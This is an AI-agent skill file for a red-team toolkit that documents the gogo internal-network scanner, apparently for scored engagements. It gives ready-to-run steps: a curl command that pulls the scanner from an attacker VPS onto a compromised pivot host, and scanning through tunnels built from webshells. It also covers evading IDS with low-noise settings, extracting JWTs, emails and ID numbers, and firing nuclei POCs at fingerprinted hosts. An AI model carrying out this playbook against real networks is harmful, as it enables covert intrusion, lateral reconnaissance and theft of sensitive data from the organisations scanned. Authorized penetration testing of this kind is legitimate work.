---
name: gogo-intranet
description: "gogo v2.15.0 high-performance intranet scanning engine: smart/supersmart modes, active + passive fingerprinting, key-information extraction (title/cert/JWT/email/ID number), nuclei-template POCs, controllable low-noise packet sending"
whenToUse: After entering the internal network, map large ranges (/16 /12) quickly, collect fingerprints and key information, and send as few packets as possible to stay unnoticed
role: internal
enabled: true
---

# gogo (internal-network mapping and fingerprinting engine)

`gogo` = **a highly concurrent, low-noise, highly configurable mapping engine** from Chain Reactors, designed for red-team internal-network work:
minimum-packet principle, active + passive fingerprinting, key-information extraction, an engine-level POC engine (neutron, nuclei-template compatible),
plus DSL/workflow customisation. **gogo spreads the surface out first; fscan then hits the entry points.**

## Division of Labour with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strengths | Mapping large ranges, fingerprinting, information extraction, controllable packet rate | Weak-password brute force, unauthorized services, high-risk vulnerabilities, exploitation |
| Default noise | Low (`--opsec`, threads/timeouts tunable) | High (600 threads + brute force + POC all on) |
| Output | `.dat` (deflate JSON Lines) + formatting | txt/json/csv |
| Typical use | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binaries

```
local : $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, ships 3138 fingerprints)
        $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
        $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS   : http://<YOUR_VPS_IP>:9100/gogo                          (payload directory of the vps-reverse-shell skill)
docs  : https://chainreactors.github.io/wiki/gogo/
tmpl  : https://github.com/chainreactors/templates

# run it on the pivot host/target
curl -o gogo http://<YOUR_VPS_IP>:9100/gogo && chmod +x gogo
```

The installer script does not download gogo; place it at the main file path yourself. Windows and ARM files must be supplied yourself too; on the current platform only the main file above is used.

**Zero dependencies**: one static binary with every fingerprint and extraction rule built in — it runs even on Windows 2003. **No** extra config file is needed.

## Discipline

1. **Scope**: keep out-of-scope segments away with `--exclude` / `--exclude-file`; do not scan office networks or cloud metadata ranges.
2. **Reconnoitre before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` — internal topology often saves you half the scan.
3. **OPSEC**: add `--opsec` in sensitive environments, hold threads at `-t 200~500`, timeout `-d 3`; always filter large ranges with `--ping` first.
4. **Never `-p -` (all ports) against a large range** — that is suicidal packet volume; do `top2` first, then full ports on live hosts only.

## Core Concepts

### Port presets (the soul of this tool)

```bash
gogo -P port        # list every preset tag and its ports
```

Common tags: `top1`(80,443,8080) · `top2`(hundreds of common web/service ports) · `top3` · `common`(common internal ports) ·
`win`(135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all`(everything)

```bash
p combination: -p top2,win,db          # any comma-separated combination
p range:       -p 1-1000               # interval
p all:         -p -                    # equals 1-65535 (use with care)
p single:      -p 6379,mysql,12345
```

### Three scan modes

| Mode | Flag | Fits |
| --- | --- | --- |
| default | (default) | Single IP / small range (up to /24) |
| smart | `-m s` | /24~/16, A/B-segment probing + heuristic fan-out |
| supersmart | `-m ss` | Internal networks larger than /16; probe first, then select segments |
| sc | `-m sc` | Known target segment where you want finer port coverage |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### workflow (save complex commands as presets)

```bash
gogo -P workflow     # list every workflow
gogo -w 10           # same as the supersmart full run over 10.0.0.0/8 (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # the common internal /24 blocks (the 10/172/192 ranges)
gogo -w 10 -i 11.0.0.0/8 -p top2   # the command line overrides workflow parameters
```

## Parameter Reference (measured against v2.15.0 `-h`)

> **Multi-character long flags need double dashes**: `--ipp`, `--sp`, `--ef`, `--af`. A single dash is only for one-character flags such as `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   targets, several comma-separated
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> target list file        -L  read targets from stdin
-j <file> reuse a previous result (.dat) or an ip:port list and keep digging     -J  read it from stdin
```

**Output**
```
-f <file>        output filename         --path  output directory
-o <fmt>         console output format   -O <fmt>  file output format (jsonlines by default)
--af             auto-name the output file (.dat, deflate JSON Lines)
--hf             auto-name a hidden file   -C  disable compression      --tee  keep console output as well
-q/--quiet       logs off, results only (mandatory when chaining other tools)
-F <file>        format an existing .dat result
--filter / --output-filter / --scan-filter   historical filter / live filter / early stop
```

**Smart scanning**
```
-m/--mod  default|s|ss|sc    scan mode
--ping                       ICMP filter first (mandatory on large ranges)
-n/--no                      smart scan only, do not enter the default scan
--sp   smart port probe (80 by default, icmp by default in ss mode)
--ipp  A/B-segment IP probe (1,254 by default)
```

**Performance and stealth**
```
-t/--thread <n>     concurrency (4000 by default on linux; 200~1000 recommended inside a network)
-d/--timeout <sec>  timeout (2 by default)
-D/--ssl-timeout    SSL timeout
--opsec             low-noise mode (turn it on in sensitive environments)
-s/--spray          port-first spraying (auto-enabled when port count > 500)
--no-spray          force spraying off
```

**Fingerprinting and extraction**
```
-v/--verbose         active fingerprinting (without it you only get passive fingerprints — less information, but quiet)
--ff <file>          custom fingerprint database
--extract "<regex>"  custom extraction regex
gogo -P extract      list the built-in extraction rules (jwt / mail / idcard / phone / ip etc.)
```

**Vulnerabilities (neutron engine)**
```
-e/--exploit         enable POC scanning (combined with -v it is written -ev)
-E <name>            pick a template by name        --ef <file>  pick a template file
--payload <s>        set the payload                --attack-type sniper|clusterbomb|pitchfork
```

**Proxy**
```
--proxy socks5://127.0.0.1:11111      # verified working, goes out through a suo5 / ssh -D tunnel
```

## Standard Operating Procedure (SOP)

```bash
# 0) Reconnoitre
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) Map a large range (quiet, liveness first, results to a file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) Read the results (human-friendly)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) Full ports plus active fingerprinting on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) Run POCs against chosen targets (only where a fingerprint is confirmed)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <template-name>

# 5) Reuse the previous result to keep digging (no rescan)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping through a tunnel (the main path in internal-network work)

```bash
# Prerequisites: a socks5 built by the suo5-tunnel skill, or ssh -D from vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# Verified: gogo --proxy socks5:// really pushes traffic into the tunnel (what you scan through the VPS is the VPS's own SSH fingerprint)
```

In tunnel scenarios keep `-t` below 300 and raise `-d` to 5, otherwise packet loss through the tunnel produces false results.

## Recording Results to the Store (mandatory)

gogo's `.dat` is compressed JSON Lines — format it, then parse and record it:

```bash
./gogo -F ./result.dat -o json -f result.json      # convert to JSON (measured output structure below)
python3 tools/parse.py result.json
# Parse notes: the top level is {config, ip, data:[...]}, and each entry carries ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# one measured entry: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# Store discipline (same as fscan)
redteam_asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
redteam_web_list       # the web fingerprinting skill fills in URL/title afterwards
redteam_vuln_add       { engagement, target, name, severity, evidence_ref }   # must carry evidence
```

**Note**: write gogo's framework/fingerprint results into the asset's `fingerprint` field; do not leave them sitting in the terminal.
Sensitive information pulled out by extraction (email/ID number/JWT) counts toward the "large volume of sensitive information" score item — record it with `redteam_vuln_add` +
`redteam_score_hit`, with the evidence under `runs/`.

## Troubleshooting

| Symptom | Action |
| --- | --- |
| Flag errors | Long flags take double dashes (`--af`, not `-af`); `-P` only accepts `port/workflow/neutron/extract` |
| Result file not found | `--af` writes **next to the binary**; add `--path` to pick the directory |
| Large range yields almost nothing | `--ping` skips hosts that block ICMP; drop `--ping` or tune the probe with `--ipp` |
| Scan is too slow | Raise `-t`, lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` on large ranges |
| IDS notices you | `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; do not use `-p -` |
| Mass timeouts through a tunnel | Lower `-t`, raise `-d` — tunnel bandwidth is the bottleneck |
| Want results without logs | `-q` (mandatory when chaining other tools) |

## Related Skills

- `fscan-intranet`: brute force and exploitation once the surface is mapped
- `suo5-tunnel`: WebShell → SOCKS5, giving gogo its `--proxy` entry point
- `vps-reverse-shell`: tunnels and payload delivery
- `web-fingerprint` / `asset-correlation`: turn gogo's results into an asset graph
